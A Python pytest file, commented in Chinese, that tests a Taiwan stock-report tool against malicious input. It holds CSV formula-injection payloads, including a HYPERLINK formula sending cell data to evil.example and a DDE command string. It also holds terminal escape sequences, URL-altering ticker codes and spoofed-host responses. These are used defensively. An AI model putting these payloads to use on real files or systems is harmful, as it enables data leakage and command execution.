"""滲透測試案例：惡意或異常的外部資料不得造成危害或讓程式崩潰。"""
import csv

import pytest
import requests

from tw_stock import config, ticker_source
from tw_stock.news_scorer import score_news
from tw_stock.report import build_report, write_csv
from tw_stock.sanitize import clean_text, neutralize_formula
from tw_stock.stock_analyzer import build_result

HEADER = '"證券代號","證券名稱","成交金額",\n'


@pytest.mark.parametrize("payload", [
    '=HYPERLINK("http://evil.example/?x="&A1,"click")',
    "=cmd|'/c calc'!A1", "+1+1", "-2+3", "@SUM(A1)", "  =1+1", "\t=1+1", "\r=1+1",
    "＝1+1", "\u200b=1+1",
])
def test_csv_formula_injection_is_neutralized(tmp_path, payload):
    _, summary = score_news([{"content": {"title": payload}}])
    df = build_report([build_result("2330.TW", -0.5, None, None, 0, summary)])
    path = write_csv(df, str(tmp_path / "out.csv"))
    with open(path, encoding="utf-8-sig", newline="") as f:
        row = next(csv.DictReader(f))
    assert not row["最新動態"].lstrip().startswith(("=", "+", "-", "@", "＝"))
    assert row["10年漲幅"] == "-50.00%"  # 正常的負數欄位不受影響


def test_terminal_escape_and_control_characters_are_stripped():
    dirty = "\x1b]0;pwned\x07\x1b[2J成長\r\n偽造行\u202egnp.exe\x00"
    cleaned = clean_text(dirty, 200)
    assert not any(c in cleaned for c in "\x1b\x07\r\n\u202e\x00")


@pytest.mark.parametrize("item", [
    None, "string", 5, {}, {"title": None}, {"title": 123}, {"content": None},
    {"content": "x"}, {"content": {"title": ["list"]}},
])
def test_malformed_news_items_do_not_crash(item):
    assert score_news([item]) == (0, "")


def test_huge_title_is_truncated():
    _, summary = score_news([{"title": "成長" * 5_000_000}])
    assert len(summary) <= config.MAX_TITLE_LENGTH


@pytest.mark.parametrize("code", [
    "../a", "a/..", "?x=1", "2330&", "%2e%", "１２３４", "ABCD", "=0050", "23 0",
])
def test_ticker_codes_that_could_alter_urls_are_rejected(code):
    text = HEADER + f'"{code}","x","1,000",\n'
    assert ticker_source.parse_top_tickers(text) == []


@pytest.mark.parametrize("text", [
    "", "<html>503 Service Unavailable</html>", '"證券代號"\n', HEADER,
    HEADER + '"2330","x","--",\n', HEADER + '"2330"\n', HEADER + '"2330","x","nan",\n',
])
def test_malformed_twse_payloads_yield_no_tickers(text):
    assert ticker_source.parse_top_tickers(text) == []


def test_bad_rows_do_not_discard_good_rows():
    text = HEADER + '"9999","x","--",\n"2330","x","5,000",\n"備註:"\n'
    assert ticker_source.parse_top_tickers(text) == ["2330.TW"]


class FakeResponse:
    def __init__(self, body=b"", status=200, url=config.TWSE_URL):
        self.body, self.status_code, self.url = body, status, url

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def raise_for_status(self):
        if self.status_code >= 400:
            raise requests.HTTPError(str(self.status_code))

    def iter_content(self, chunk_size):
        for i in range(0, len(self.body), chunk_size):
            yield self.body[i:i + chunk_size]


def _serve(monkeypatch, response):
    seen = {}

    def fake_get(url, **kwargs):
        seen.update(kwargs)
        return response

    monkeypatch.setattr(ticker_source.requests, "get", fake_get)
    return seen


def test_request_has_timeout_and_keeps_tls_verification(monkeypatch):
    seen = _serve(monkeypatch, FakeResponse((HEADER + '"2330","x","1",\n').encode("cp950")))
    assert ticker_source.get_dynamic_top_tickers() == ["2330.TW"]
    assert seen["timeout"] > 0 and seen.get("verify", True) is True


@pytest.mark.parametrize("response", [
    FakeResponse(status=500),
    FakeResponse(url="http://www.twse.com.tw/x"),
    FakeResponse(url="https://twse.com.tw.evil.example/x"),
    FakeResponse(url="https://eviltwse.com.tw/x"),
    FakeResponse(b"x" * (config.TWSE_MAX_BYTES + 1)),
])
def test_hostile_http_responses_fall_back(monkeypatch, response):
    _serve(monkeypatch, response)
    assert ticker_source.get_dynamic_top_tickers(sleep=lambda _: None) == config.FALLBACK_TICKERS


@pytest.mark.parametrize("value", ["=1+1", "+x", "-x", "@x"])
def test_neutralize_formula(value):
    assert neutralize_formula(value) == "'" + value
